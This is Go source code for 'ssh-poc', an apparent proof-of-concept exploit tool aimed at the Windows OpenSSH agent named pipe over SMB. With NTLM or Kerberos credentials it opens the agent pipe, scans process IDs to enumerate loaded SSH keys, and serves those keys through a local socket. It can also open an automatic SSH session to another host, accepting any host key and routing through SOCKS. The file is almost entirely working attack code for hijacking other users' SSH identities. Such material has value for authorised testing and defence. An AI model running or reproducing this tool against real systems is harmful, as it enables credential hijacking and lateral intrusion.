package main

import (
	"bufio"
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"net"
	"os"
	"os/exec"
	"strings"
	"sync"
	"time"

	kerberos "github.com/TheManticoreProject/Manticore/network/kerberos/v5"
	smb "github.com/TheManticoreProject/Manticore/network/smb/smb_v20/client"
	"github.com/TheManticoreProject/Manticore/network/tcp"
	"github.com/TheManticoreProject/Manticore/windows/credentials"
)

const pipeName = "openssh-ssh-agent"

const helpText = `ssh-poc checks and exercises the Windows OpenSSH agent PID issue over SMB.

Usage
  ssh-poc analyze CREDENTIAL (--host HOST | --hosts FILE) [OPTIONS]
  ssh-poc exploit CREDENTIAL --host HOST --pids LIST [OPTIONS]

Examples
  ssh-poc analyze 'LAB\testuser:your-password' --host labhost.example.test
  ssh-poc analyze 'LAB\testuser:your-password' --hosts hosts.txt
  ssh-poc analyze 'LAB\testuser:your-password' --host labhost.example.test --find-ssh-keys
  ssh-poc analyze 'EXAMPLE.TEST\testuser:your-password' --host labhost.example.test \
    --auth kerberos --kdc dc.example.test
  KRB5CCNAME=FILE:/path/to/user.ccache ssh-poc analyze 'EXAMPLE.TEST\testuser' \
    --host labhost.example.test --auth kerberos --kdc dc.example.test
  ssh-poc exploit 'LAB\testuser:your-password' --host labhost.example.test \
    --pids 2500,4200
  ssh-poc exploit 'LAB\testuser:your-password' --host labhost.example.test \
    --pids 4200 --auto 'LAB\admin@sshserver.example.test'

Analysis
  By default, open the agent pipe once using PID 4 to check remote access.
  --find-ssh-keys     Also search PIDs for accessible SSH agent keys.
                      The default searches 4-10000 in steps of four.
                      Use --pids to select different IDs or inclusive ranges.
                      User names come from accessible agent-key comments.
                      Public keys are listed once; every observed PID is retained.
                      One exploit command opens a socket for all discovered keys.
                      Key comments provide unverified SSH login hints.
                      New keys appear immediately. --debug shows PID batches and known keys.

Exploit
  --pids LIST         Required Windows PIDs on --host; also used by analysis.
                      Accepts 9050,10250 or 1000-1100, including mixed lists.
                      Ranges include every integer. Valid IDs: 1-4294967295.
                      Duplicate IDs are removed; at most 1000000 may be selected.
                      Exploit exposes their distinct keys through one agent.
  --socket PATH       Local Unix socket path (default: a private temporary directory).
                      Prints the socket path and serves until stopped.
  --auto USER@HOST    Open an interactive SSH session inside this binary.
                      Optional port: USER@HOST:PORT. Accepts any SSH host key automatically.
                      Uses --socks and --ns. The bridge closes when SSH exits.

Targets (choose one)
  --host HOST         Windows SMB host providing the agent pipe.
  --hosts FILE        Check one host per line. Blank lines and # comments are ignored.
                      A failed check does not stop the batch.
  --ns SERVER         DNS server, optionally SERVER:PORT (default port 53).
                      Kerberos defaults to --kdc as its DNS server.
  --socks URL         SOCKS5 proxy: socks5://[USER:PASS@]HOST:PORT or socks5h://...
                      socks5 resolves destination names here; socks5h lets the proxy resolve.
                      SMB, Kerberos, DNS and --auto SSH use the proxy.
                      Kerberos and DNS use TCP.

Authentication
  CREDENTIAL          Required 'DOMAIN\user:password' before the flags. Quote the whole value.
                      With Kerberos, omit :password to use the TGT in KRB5CCNAME.
                      FILE: caches and bare cache-file paths are supported.
  --auth MODE         ntlm (default) or kerberos.
  --kdc HOST          Required only with --auth kerberos.
                      Kerberos requires a hostname for --host; IP targets are rejected.

Output
  --debug             Show detailed analysis steps, PID batches, known keys, and errors.
                      Default output reviews each host and shows Vulnerable,
                      Not Vulnerable, or a sentence explaining the failure.
  --json              Emit one JSON object per target.
                      Status markers are colored in terminals. Set NO_COLOR=1 to disable.
  --timeout DURATION  Timeout per target or bridge startup (default 3m).
                      A running agent bridge has no time limit.
  -h, --help          Show this help.

  [*] In progress    [+] Success    [!] Known key    [-] Failure
  Exit status        0 all checks passed, 1 any check failed, 2 invalid invocation.
`

type request struct {
	Host, Auth, Domain, Username, Password, KDC string
	NameServer, Socks                           string
	CCache                                      string
	PID                                         uint32
	PIDs                                        []uint32
	Socket, Auto                                string
	FindSSHKeys                                 bool
}

type result struct {
	Host           string           `json:"host"`
	Auth           string           `json:"auth"`
	Pipe           string           `json:"pipe"`
	Stage          string           `json:"stage"`
	Status         string           `json:"status"`
	Outcome        string           `json:"outcome,omitempty"`
	Error          string           `json:"error,omitempty"`
	TimeoutStage   string           `json:"timeout_stage,omitempty"`
	PipeAccessible bool             `json:"pipe_accessible"`
	Users          []accessibleUser `json:"users,omitempty"`
	Scanned        uint64           `json:"scanned,omitempty"`
	Total          uint64           `json:"total,omitempty"`
	onStage        func(string)
}

func (res *result) setStage(stage string) {
	res.Stage = stage
	if res.onStage != nil {
		res.onStage(stage)
	}
}

func connectAgentSession(req request, res *result, progress func(string)) (client *smb.Client, err error) {
	spn := ""
	if req.Auth == "kerberos" {
		res.setStage("target")
		name, err := kerberosTargetName(req.Host)
		if err != nil {
			return nil, err
		}
		spn = "cifs/" + name
	}
	res.setStage("credentials")
	creds, err := credentials.NewCredentials(req.Domain, req.Username, req.Password, "")
	if err != nil {
		return nil, err
	}
	res.setStage("resolve")
	resolver, err := resolverFor(req)
	if err != nil {
		return nil, err
	}
	destination := req.Host
	var targetIP net.IP
	if remoteSOCKSDNS(req) {
		progress(fmt.Sprintf("[*] Using SOCKS proxy to resolve %s", displayHost(req.Host)))
	} else {
		progress(fmt.Sprintf("[*] Resolving %s", displayHost(req.Host)))
		address, err := resolveHost(resolver, req.Host)
		if err != nil {
			return nil, err
		}
		targetIP = address.IP
		destination = address.IP.String()
		progress(fmt.Sprintf("[+] Resolved %s to %s", displayHost(req.Host), address.IP))
	}
	var kerberosClient *kerberos.KerberosClient
	if req.Auth == "kerberos" {
		kerberosClient, err = prepareKerberos(req, resolver, spn, res, progress)
		if err != nil {
			return nil, err
		}
	}
	res.setStage("smb_connect")
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	socket, err := dialTarget(ctx, req, resolver, "tcp", net.JoinHostPort(destination, "445"))
	if err != nil {
		return nil, err
	}
	client = smb.NewFromTransport(tcp.NewTCPTransportFromConn(socket), targetIP, 445)
	client.ServerName = req.Host
	client.ProcessID = req.PID
	if client.ProcessID == 0 {
		client.ProcessID = 4
	}
	client.Transport.SetTimeout(5 * time.Second)
	defer func() {
		if err != nil {
			client.Disconnect()
		}
	}()
	res.setStage("smb_negotiate")
	if err = client.Negotiate(); err != nil {
		return client, err
	}
	res.setStage("authenticate")
	account := displayIdentity(req.Domain + `\` + req.Username)
	if kerberosClient != nil {
		account = displayIdentity(kerberosClient.Realm() + `\` + kerberosClient.Username())
	}
	progress(fmt.Sprintf("[*] Authenticating to SMB %s as %s", displayHost(req.Host), account))
	switch req.Auth {
	case "ntlm":
		err = client.SessionSetup(creds)
	case "kerberos":
		err = client.SessionSetupKerberosWithClient(kerberosClient, spn)
	default:
		err = fmt.Errorf("unsupported authentication mode %q", req.Auth)
	}
	if err != nil {
		return client, err
	}
	progress("authenticated")
	res.setStage("ipc_tree_connect")
	if err = client.TreeConnect("IPC$"); err != nil {
		return client, err
	}
	return client, nil
}

func closeAgentSession(client *smb.Client) {
	client.TreeDisconnect()
	client.Logoff()
	client.Disconnect()
}

func probeConnected(req request, res *result, client *smb.Client, progress func(string), scanProgress func(scanUpdate)) error {
	res.setStage("pipe_open")
	client.ProcessID = 4
	handle, err := openAgent(client)
	if err != nil {
		return err
	}
	res.PipeAccessible = true
	progress("pipe_opened")
	res.setStage("pipe_close")
	if err := client.CloseFile(handle); err != nil {
		return err
	}
	if !req.FindSSHKeys {
		res.setStage("pipe_open")
		return nil
	}
	res.setStage("accessible_users")
	progress("accessible_users")
	res.Users, err = scanUsers(req, client, func(update scanUpdate) {
		res.Scanned, res.Total = update.Done, update.Total
		scanProgress(update)
	})
	return err
}

func probe(req request, res *result, progress func(string), scanProgress func(scanUpdate)) error {
	client, err := connectAgentSession(req, res, progress)
	if err != nil {
		return err
	}
	defer func() {
		previous := res.Stage
		res.setStage("session_close")
		closeAgentSession(client)
		res.setStage(previous)
	}()
	return probeConnected(req, res, client, progress, scanProgress)
}

func run(args []string) int {
	var req request
	exploit := len(args) > 0 && args[0] == "exploit"
	var credential string
	if len(args) > 0 && (args[0] == "analyze" || exploit) {
		args = args[1:]
		if len(args) > 0 && !strings.HasPrefix(args[0], "-") {
			credential, args = args[0], args[1:]
		}
	}
	if len(args) == 0 || (len(args) == 1 && (args[0] == "-h" || args[0] == "--help")) {
		fmt.Print(helpText)
		return 0
	}
	options := flag.NewFlagSet("ssh-poc analyze", flag.ContinueOnError)
	options.Usage = func() {
		fmt.Fprint(options.Output(), helpText)
	}
	options.StringVar(&req.Host, "host", "", "Windows server DNS name or IP address")
	options.StringVar(&req.NameServer, "ns", "", "DNS server (Kerberos defaults to the KDC)")
	options.StringVar(&req.Socks, "socks", "", "SOCKS5 or SOCKS5h proxy URL")
	hostFile := options.String("hosts", "", "file with one target per line")
	options.StringVar(&req.Auth, "auth", "ntlm", "ntlm or kerberos")
	options.StringVar(&req.KDC, "kdc", "", "KDC hostname or IP address for Kerberos")
	pids := options.String("pids", "", "Windows PIDs and inclusive ranges, separated by commas")
	options.StringVar(&req.Socket, "socket", "", "local Unix agent socket path")
	options.StringVar(&req.Auto, "auto", "", "open an SSH session as USER@HOST")
	options.BoolVar(&req.FindSSHKeys, "find-ssh-keys", false, "scan PIDs for accessible agent identities")
	timeout := options.Duration("timeout", 3*time.Minute, "timeout per target")
	jsonOutput := options.Bool("json", false, "emit one JSON result per target")
	debugOutput := options.Bool("debug", false, "show detailed analysis output")
	if err := options.Parse(args); err != nil {
		if err == flag.ErrHelp {
			return 0
		}
		return 2
	}

	if options.NArg() != 0 || (req.Host == "") == (*hostFile == "") ||
		(req.Auth != "ntlm" && req.Auth != "kerberos") || *timeout <= 0 {
		errorln("[-] Use --host or --hosts, --auth ntlm|kerberos, and a positive timeout. See --help.")
		return 2
	}
	if req.Auth == "kerberos" && req.Host != "" {
		if _, err := kerberosTargetName(req.Host); err != nil {
			errorf("[-] %v\n", err)
			return 2
		}
	}
	if req.Auth == "kerberos" && req.KDC == "" {
		errorln("[-] --auth kerberos requires --kdc HOST.")
		return 2
	}
	if _, err := parseSocks(req.Socks); err != nil {
		errorf("[-] %v\n", err)
		return 2
	}
	if _, err := dnsServerAddress(req); err != nil {
		errorf("[-] %v\n", err)
		return 2
	}
	if exploit && (*hostFile != "" || *pids == "" || *jsonOutput) {
		errorln("[-] exploit requires --host and --pids. Use terminal output.")
		return 2
	}
	if exploit {
		if err := configureExploitPIDs(&req, *pids); err != nil {
			errorf("[-] %v\n", err)
			return 2
		}
	}
	provided := make(map[string]bool)
	options.Visit(func(option *flag.Flag) {
		provided[option.Name] = true
	})
	if err := configureAnalysis(&req, exploit, *pids, provided); err != nil {
		errorf("[-] %v\n", err)
		return 2
	}
	if provided["auto"] {
		if !exploit {
			errorln("[-] --auto is only available with exploit.")
			return 2
		}
		if err := validateAutoTarget(req.Auto); err != nil {
			errorf("[-] %v\n", err)
			return 2
		}
	}
	account, password, _ := strings.Cut(credential, ":")
	domain, username, hasDomain := strings.Cut(account, `\`)
	if !hasDomain || domain == "" || username == "" {
		errorln("[-] Provide the positional credential as 'DOMAIN\\user:password' before the flags.")
		return 2
	}
	req.Domain, req.Username, req.Password = domain, username, password
	if req.Password == "" {
		if req.Auth != "kerberos" {
			errorln("[-] NTLM requires 'DOMAIN\\user:password'.")
			return 2
		}
		var err error
		req.CCache, err = kerberosCachePath(os.Getenv("KRB5CCNAME"))
		if err != nil {
			errorf("[-] %v\n", err)
			return 2
		}
	}
	if exploit {
		var deadlineMu sync.Mutex
		bridgeStarted := false
		deadline := time.AfterFunc(*timeout, func() {
			deadlineMu.Lock()
			defer deadlineMu.Unlock()
			if bridgeStarted {
				return
			}
			errorf("[-] Error: Agent bridge startup exceeded %s.\n", *timeout)
			os.Exit(1)
		})
		defer deadline.Stop()
		onBridgeStarted := func() {
			deadlineMu.Lock()
			defer deadlineMu.Unlock()
			bridgeStarted = true
			deadline.Stop()
		}
		if err := exploitAgent(req, *debugOutput, onBridgeStarted); err != nil {
			errorf("[-] Error: %v\n", err)
			return 1
		}
		return 0
	}
	hosts := []string{req.Host}
	if *hostFile != "" {
		var err error
		hosts, err = readHosts(*hostFile)
		if err != nil {
			errorf("[-] %v\n", err)
			return 2
		}
	}
	executable, err := os.Executable()
	if err != nil {
		errorf("[-] %v\n", err)
		return 2
	}
	exit := 0
	for i, host := range hosts {
		req.Host = host
		if !*jsonOutput {
			if i > 0 {
				fmt.Println()
			}
			printReview(req)
		}
		res := runTarget(executable, req, *timeout, *debugOutput && !*jsonOutput, req.FindSSHKeys && !*jsonOutput)
		res.Outcome = analysisOutcome(res)
		if *jsonOutput {
			if err := json.NewEncoder(os.Stdout).Encode(res); err != nil {
				return 2
			}
		} else {
			if *debugOutput {
				printResult(res)
			}
			if !req.FindSSHKeys || !res.PipeAccessible {
				statusln(vulnerabilityResult(res))
			} else if res.Status == "opened" && len(res.Users) == 0 {
				statusln("[*] No SSH agent keys were found in the scanned PID range. The agent may have no keys loaded. Specify `--pids` to scan a different range.")
			}
			if res.PipeAccessible && res.Status != "opened" {
				statusln(failureResult(res))
			}
			printAccessibleKeys(req, res.Users, credential, os.Args[0], *timeout, provided)
		}
		if res.Status != "opened" {
			exit = 1
		}
	}
	return exit
}

func readHosts(path string) ([]string, error) {
	file, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer file.Close()
	var hosts []string
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line, _, _ := strings.Cut(scanner.Text(), "#")
		if host := strings.TrimSpace(line); host != "" {
			hosts = append(hosts, host)
		}
	}
	if err := scanner.Err(); err != nil {
		return nil, err
	}
	if len(hosts) == 0 {
		return nil, fmt.Errorf("no targets in %s", path)
	}
	return hosts, nil
}

// A child process gives each target a firm deadline, including Kerberos I/O.
// Credentials are passed through stdin, not copied to the child's arguments.
type probeEvent struct {
	Stage    string
	Progress string
	Scan     *scanUpdate
	Result   *result
}

func runTarget(executable string, req request, timeout time.Duration, progress, scanProgress bool) result {
	res := result{Host: displayHost(req.Host), Auth: req.Auth, Pipe: pipeName, Stage: "worker_start", Status: "failed"}
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	cmd := exec.CommandContext(ctx, executable, "--probe-worker")
	input, err := json.Marshal(req)
	if err != nil {
		res.Error = err.Error()
		return res
	}
	cmd.Stdin = strings.NewReader(string(input))
	output, err := cmd.StdoutPipe()
	if err == nil {
		err = cmd.Start()
	}
	if err != nil {
		if ctx.Err() != nil {
			markTimeout(&res, timeout)
		} else {
			res.Stage, res.Error = "worker", err.Error()
		}
		return res
	}
	decoder := json.NewDecoder(output)
	var report *result
	var lastBatchDone uint64
	batchAnnounced := false
	for {
		var event probeEvent
		if err = decoder.Decode(&event); err != nil {
			break
		}
		if event.Stage != "" {
			res.Stage = event.Stage
		}
		if event.Progress == "pipe_opened" {
			res.PipeAccessible = true
		}
		if event.Progress != "" && (progress || scanProgress && event.Progress == "accessible_users") {
			if event.Progress == "accessible_users" {
				statusf("[*] Sending SSH2_AGENTC_REQUEST_IDENTITIES to %s for %s\n", pipeName, pidSelectionLabel(req.PIDs))
			} else {
				printProgress(event.Progress)
			}
		}
		if update := event.Scan; update != nil {
			res.Users, res.Scanned, res.Total = update.Users, update.Done, update.Total
			if scanProgress {
				if len(update.Found) != 0 {
					statusf("[+] %s\n", impersonationResult(update.PID, update.Found))
				}
				if progress && update.KnownKeys > 0 {
					statusf("[!] %s\n", duplicateKeysResult(update.PID, update.KnownKeys))
				}
				if batch, ok := nextPIDBatch(req, *update); progress && ok && (!batchAnnounced || lastBatchDone != update.Done) {
					statusf("[*] Attempting %s\n", batch)
					lastBatchDone, batchAnnounced = update.Done, true
				}
			}
		}
		if event.Result != nil {
			report = event.Result
		}
	}
	waitErr := cmd.Wait()
	if report != nil {
		return *report
	}
	if ctx.Err() != nil {
		markTimeout(&res, timeout)
	} else if waitErr != nil {
		res.Stage, res.Error = "worker", waitErr.Error()
	} else {
		res.Stage, res.Error = "worker", "no result returned"
	}
	return res
}

func markTimeout(res *result, timeout time.Duration) {
	res.TimeoutStage, res.Stage = res.Stage, "timeout"
	res.Error = fmt.Sprintf("Timed out while %s. The per-target timeout was %s.", stageOperation(res.TimeoutStage), timeout)
	if res.Total != 0 {
		res.Error += fmt.Sprintf(" The last reported PID scan progress was %d of %d probes; increase --timeout to finish the range.", res.Scanned, res.Total)
	}
}

func printResult(res result) {
	if res.Status == "opened" {
		return
	}
	switch res.Stage {
	case "authenticate":
		statusf("[-] Authentication failed: %s\n", res.Error)
	case "pipe_open":
		detail := strings.ToLower(res.Error)
		if strings.Contains(detail, "0xc0000034") || strings.Contains(detail, "0xc000000f") {
			statusf("[-] Named pipe does not exist: %s\n", res.Pipe)
		} else {
			statusf("[-] Named pipe open failed: %s\n", res.Error)
		}
	default:
		statusf("[-] %s: %s\n", strings.ReplaceAll(res.Stage, "_", " "), res.Error)
	}
}

func worker() int {
	var req request
	if err := json.NewDecoder(os.Stdin).Decode(&req); err != nil {
		return 2
	}
	encoder := json.NewEncoder(os.Stdout)
	res := result{Host: displayHost(req.Host), Auth: req.Auth, Pipe: pipeName, Status: "opened"}
	res.onStage = func(stage string) { _ = encoder.Encode(probeEvent{Stage: stage}) }
	if err := probe(req, &res, func(stage string) { _ = encoder.Encode(probeEvent{Progress: stage}) }, func(update scanUpdate) { _ = encoder.Encode(probeEvent{Scan: &update}) }); err != nil {
		res.Status, res.Error = "failed", err.Error()
	}
	if err := encoder.Encode(probeEvent{Result: &res}); err != nil {
		return 2
	}
	return 0
}

func main() {
	if len(os.Args) == 2 && os.Args[1] == "--probe-worker" {
		os.Exit(worker())
	}
	os.Exit(run(os.Args[1:]))
}
